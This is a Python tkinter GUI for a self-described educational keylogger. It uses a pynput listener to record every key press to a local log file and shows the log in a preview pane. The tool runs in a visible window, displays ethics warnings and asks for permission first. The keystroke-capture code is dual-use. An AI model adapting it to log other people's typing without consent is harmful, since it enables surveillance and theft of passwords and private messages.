#!/usr/bin/env python3
"""
Working Simple Keylogger GUI - Educational Project
Use Ethically and Responsibly

A simple, reliable GUI interface for the Simple Keylogger
"""

import tkinter as tk
from tkinter import ttk, messagebox, filedialog, scrolledtext
import threading
import time
import os
from datetime import datetime

# Import our modules
from config import *
from utils import *
from keylogger import start_keylogger

class WorkingKeyloggerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Simple Keylogger - Educational Project")
        self.root.geometry("800x600")
        self.root.configure(bg='#2c3e50')
        
        # Variables
        self.is_running = False
        self.log_file = None
        self.start_time = None
        self.keylogger_thread = None
        
        # Create GUI
        self.create_widgets()
        
        # Update status
        self.update_status()
        
        # Center window
        self.center_window()
    
    def create_widgets(self):
        """Create GUI widgets"""
        
        # Main container
        main_frame = tk.Frame(self.root, bg='#2c3e50')
        main_frame.pack(fill="both", expand=True, padx=20, pady=20)
        
        # Title
        title = tk.Label(main_frame, text="Simple Keylogger", 
                        font=("Arial", 20, "bold"), 
                        fg='#ecf0f1', bg='#2c3e50')
        title.pack(pady=10)
        
        # Subtitle
        subtitle = tk.Label(main_frame, text="Educational Project - Use Ethically", 
                           font=("Arial", 12), 
                           fg='#bdc3c7', bg='#2c3e50')
        subtitle.pack()
        
        # Warning frame
        warning_frame = tk.LabelFrame(main_frame, text="⚠️ ETHICAL CONSIDERATIONS", 
                                     fg='#e74c3c', bg='#34495e', font=("Arial", 10, "bold"))
        warning_frame.pack(fill="x", pady=10)
        
        warning_text = """This tool is for EDUCATIONAL PURPOSES ONLY.
• NEVER use without explicit permission
• NEVER use for malicious purposes  
• RESPECT privacy and legal boundaries"""
        
        warning_label = tk.Label(warning_frame, text=warning_text, 
                                fg='#e74c3c', bg='#34495e', font=("Arial", 10))
        warning_label.pack(padx=10, pady=10)
        
        # Control frame
        control_frame = tk.LabelFrame(main_frame, text="Controls", 
                                     fg='#ecf0f1', bg='#34495e', font=("Arial", 12, "bold"))
        control_frame.pack(fill="x", pady=10)
        
        # Start/Stop button
        self.start_btn = tk.Button(control_frame, text="Start Keylogger", 
                                  command=self.toggle_keylogger, 
                                  bg='#27ae60', fg='white', 
                                  font=("Arial", 12, "bold"),
                                  relief='flat', padx=20, pady=10)
        self.start_btn.pack(side="left", padx=10, pady=10)
        
        # Log file entry
        tk.Label(control_frame, text="Log File:", 
                fg='#ecf0f1', bg='#34495e', font=("Arial", 10)).pack(side="left", padx=(20, 5))
        
        self.log_file_var = tk.StringVar(value="auto")
        log_entry = tk.Entry(control_frame, textvariable=self.log_file_var, 
                            width=25, font=("Arial", 10))
        log_entry.pack(side="left", padx=5)
        
        browse_btn = tk.Button(control_frame, text="Browse", 
                              command=self.browse_file,
                              bg='#3498db', fg='white', 
                              font=("Arial", 10), relief='flat')
        browse_btn.pack(side="left", padx=5)
        
        # Status frame
        status_frame = tk.LabelFrame(main_frame, text="Status", 
                                    fg='#ecf0f1', bg='#34495e', font=("Arial", 12, "bold"))
        status_frame.pack(fill="x", pady=10)
        
        # Status labels
        self.status_label = tk.Label(status_frame, text="Status: Stopped", 
                                    fg='#ecf0f1', bg='#34495e', font=("Arial", 10))
        self.status_label.pack(anchor="w", padx=10, pady=2)
        
        self.log_file_label = tk.Label(status_frame, text="Log File: None", 
                                      fg='#ecf0f1', bg='#34495e', font=("Arial", 10))
        self.log_file_label.pack(anchor="w", padx=10, pady=2)
        
        self.runtime_label = tk.Label(status_frame, text="Runtime: 00:00:00", 
                                     fg='#ecf0f1', bg='#34495e', font=("Arial", 10))
        self.runtime_label.pack(anchor="w", padx=10, pady=2)
        
        self.log_size_label = tk.Label(status_frame, text="Log Size: 0 KB", 
                                      fg='#ecf0f1', bg='#34495e', font=("Arial", 10))
        self.log_size_label.pack(anchor="w", padx=10, pady=2)
        
        # Log preview frame
        preview_frame = tk.LabelFrame(main_frame, text="Log Preview", 
                                     fg='#ecf0f1', bg='#34495e', font=("Arial", 12, "bold"))
        preview_frame.pack(fill="both", expand=True, pady=10)
        
        # Log preview text
        self.log_text = scrolledtext.ScrolledText(
            preview_frame, 
            height=15, 
            font=("Consolas", 9),
            bg='#2c3e50',
            fg='#ecf0f1',
            insertbackground='#ecf0f1'
        )
        self.log_text.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Action buttons frame
        action_frame = tk.Frame(main_frame, bg='#2c3e50')
        action_frame.pack(fill="x", pady=10)
        
        # Action buttons
        refresh_btn = tk.Button(action_frame, text="Refresh Log", 
                               command=self.refresh_log,
                               bg='#3498db', fg='white', 
                               font=("Arial", 10), relief='flat')
        refresh_btn.pack(side="left", padx=5)
        
        open_btn = tk.Button(action_frame, text="Open Log File", 
                            command=self.open_log,
                            bg='#3498db', fg='white', 
                            font=("Arial", 10), relief='flat')
        open_btn.pack(side="left", padx=5)
        
        clear_btn = tk.Button(action_frame, text="Clear Log", 
                             command=self.clear_log,
                             bg='#e74c3c', fg='white', 
                             font=("Arial", 10), relief='flat')
        clear_btn.pack(side="left", padx=5)
        
        help_btn = tk.Button(action_frame, text="Help", 
                            command=self.show_help,
                            bg='#f39c12', fg='white', 
                            font=("Arial", 10), relief='flat')
        help_btn.pack(side="right", padx=5)
    
    def toggle_keylogger(self):
        """Start or stop the keylogger"""
        if not self.is_running:
            self.start_keylogger()
        else:
            self.stop_keylogger()
    
    def start_keylogger(self):
        """Start the keylogger"""
        # Check permission
        if not check_permission():
            if not self.request_permission():
                return
        
        # Get log file
        log_filename = None
        if self.log_file_var.get() != "auto":
            log_filename = self.log_file_var.get()
        
        # Start in thread
        self.keylogger_thread = threading.Thread(
            target=self.run_keylogger,
            args=(log_filename,),
            daemon=True
        )
        self.keylogger_thread.start()
        
        # Update UI
        self.is_running = True
        self.start_time = time.time()
        self.start_btn.config(text="Stop Keylogger", bg='#e74c3c')
        self.status_label.config(text="Status: Running", fg='#27ae60')
        
        messagebox.showinfo("Started", "Keylogger is now running!")
    
    def stop_keylogger(self):
        """Stop the keylogger"""
        self.is_running = False
        self.start_btn.config(text="Start Keylogger", bg='#27ae60')
        self.status_label.config(text="Status: Stopped", fg='#ecf0f1')
        
        messagebox.showinfo("Stopped", "Keylogger has been stopped.")
    
    def run_keylogger(self, log_filename):
        """Run keylogger in thread"""
        try:
            # Import and run the keylogger without signal handlers
            from pynput import keyboard
            import os
            
            # Set up log file
            if log_filename:
                log_file = log_filename
            else:
                log_file = get_log_file_path()
            
            # Create log directory if it doesn't exist
            os.makedirs(os.path.dirname(log_file), exist_ok=True)
            
            # Create listener without signal handlers
            listener = keyboard.Listener(
                on_press=lambda key: self.on_key_press(key, log_file),
                on_release=lambda key: self.on_key_release(key)
            )
            
            # Start the listener
            listener.start()
            
            # Keep the thread alive while keylogger is running
            while self.is_running:
                time.sleep(0.1)
            
            # Stop the listener
            listener.stop()
            listener.join()
            
        except Exception as e:
            self.root.after(0, lambda: messagebox.showerror("Error", str(e)))
            self.root.after(0, self.stop_keylogger)
    
    def on_key_press(self, key, log_file):
        """Handle key press events"""
        if not self.is_running:
            return False
        
        try:
            # Check if log file size is within limits
            if not check_log_file_size(log_file):
                self.root.after(0, lambda: messagebox.showwarning("Warning", "Log file size limit reached"))
                self.root.after(0, self.stop_keylogger)
                return False
            
            # Log the key press
            log_entry(key, log_file, INCLUDE_TIMESTAMP, INCLUDE_APPLICATION)
            
            # Update GUI log preview
            self.root.after(0, self.refresh_log)
            
        except Exception as e:
            print(f"Error in key press handler: {e}")
        
        return True
    
    def on_key_release(self, key):
        """Handle key release events"""
        return True
    
    def request_permission(self):
        """Request permission"""
        result = messagebox.askyesno(
            "Permission Required",
            "This keylogger is for EDUCATIONAL PURPOSES ONLY.\n\n"
            "Do you grant permission to run this keylogger?"
        )
        
        if result:
            try:
                with open(get_permission_file_path(), 'w') as f:
                    f.write("PERMISSION_GRANTED")
                return True
            except Exception as e:
                messagebox.showerror("Error", f"Failed to create permission file: {e}")
                return False
        return False
    
    def browse_file(self):
        """Browse for log file"""
        filename = filedialog.asksaveasfilename(
            title="Select Log File",
            defaultextension=".txt",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if filename:
            self.log_file_var.set(filename)
    
    def refresh_log(self):
        """Refresh log preview"""
        log_file = get_log_file_path()
        if os.path.exists(log_file):
            try:
                with open(log_file, 'r', encoding='utf-8') as f:
                    content = f.read()
                
                self.log_text.delete(1.0, tk.END)
                self.log_text.insert(1.0, content)
                self.log_text.see(tk.END)
                
            except Exception as e:
                messagebox.showerror("Error", f"Failed to read log: {e}")
        else:
            self.log_text.delete(1.0, tk.END)
            self.log_text.insert(1.0, "No log file available")
    
    def open_log(self):
        """Open log file"""
        log_file = get_log_file_path()
        if os.path.exists(log_file):
            try:
                os.startfile(log_file)
            except Exception as e:
                messagebox.showerror("Error", f"Failed to open log: {e}")
        else:
            messagebox.showwarning("Warning", "No log file available")
    
    def clear_log(self):
        """Clear log file"""
        log_file = get_log_file_path()
        if os.path.exists(log_file):
            result = messagebox.askyesno("Clear Log", "Clear the log file?")
            if result:
                try:
                    with open(log_file, 'w') as f:
                        f.write("")
                    self.refresh_log()
                    messagebox.showinfo("Success", "Log cleared")
                except Exception as e:
                    messagebox.showerror("Error", f"Failed to clear log: {e}")
        else:
            messagebox.showwarning("Warning", "No log file to clear")
    
    def show_help(self):
        """Show help"""
        help_text = """Simple Keylogger GUI - Help

CONTROLS:
• Start/Stop: Toggle keylogger
• Browse: Select log file location
• Refresh Log: Update preview
• Open Log File: Open in editor
• Clear Log: Clear log file

EMERGENCY STOP:
• Press Ctrl+Alt+K
• Or click Stop button

ETHICAL USE:
• Educational purposes only
• Get explicit permission
• Respect privacy
• Use responsibly"""
        
        help_window = tk.Toplevel(self.root)
        help_window.title("Help")
        help_window.geometry("400x300")
        help_window.configure(bg='#2c3e50')
        
        text_widget = scrolledtext.ScrolledText(
            help_window,
            wrap=tk.WORD,
            font=("Arial", 10),
            bg='#34495e',
            fg='#ecf0f1'
        )
        text_widget.pack(fill="both", expand=True, padx=10, pady=10)
        text_widget.insert(1.0, help_text)
        text_widget.config(state=tk.DISABLED)
    
    def update_status(self):
        """Update status"""
        if self.is_running and self.start_time:
            elapsed = time.time() - self.start_time
            hours = int(elapsed // 3600)
            minutes = int((elapsed % 3600) // 60)
            seconds = int(elapsed % 60)
            runtime = f"{hours:02d}:{minutes:02d}:{seconds:02d}"
            self.runtime_label.config(text=f"Runtime: {runtime}")
        
        log_file = get_log_file_path()
        if os.path.exists(log_file):
            try:
                size_kb = os.path.getsize(log_file) / 1024
                self.log_size_label.config(text=f"Log Size: {size_kb:.1f} KB")
                self.log_file_label.config(text=f"Log File: {os.path.basename(log_file)}")
            except:
                pass
        
        # Update every second
        self.root.after(1000, self.update_status)
    
    def center_window(self):
        """Center the window on screen"""
        self.root.update_idletasks()
        width = self.root.winfo_width()
        height = self.root.winfo_height()
        x = (self.root.winfo_screenwidth() // 2) - (width // 2)
        y = (self.root.winfo_screenheight() // 2) - (height // 2)
        self.root.geometry(f'{width}x{height}+{x}+{y}')

def main():
    """Start working GUI"""
    root = tk.Tk()
    app = WorkingKeyloggerGUI(root)
    
    # Handle window closing
    def on_closing():
        if app.is_running:
            result = messagebox.askyesno("Stop Keylogger", 
                                       "Keylogger is still running. Stop it before closing?")
            if result:
                app.stop_keylogger()
        root.destroy()
    
    root.protocol("WM_DELETE_WINDOW", on_closing)
    root.mainloop()

if __name__ == "__main__":
    main() 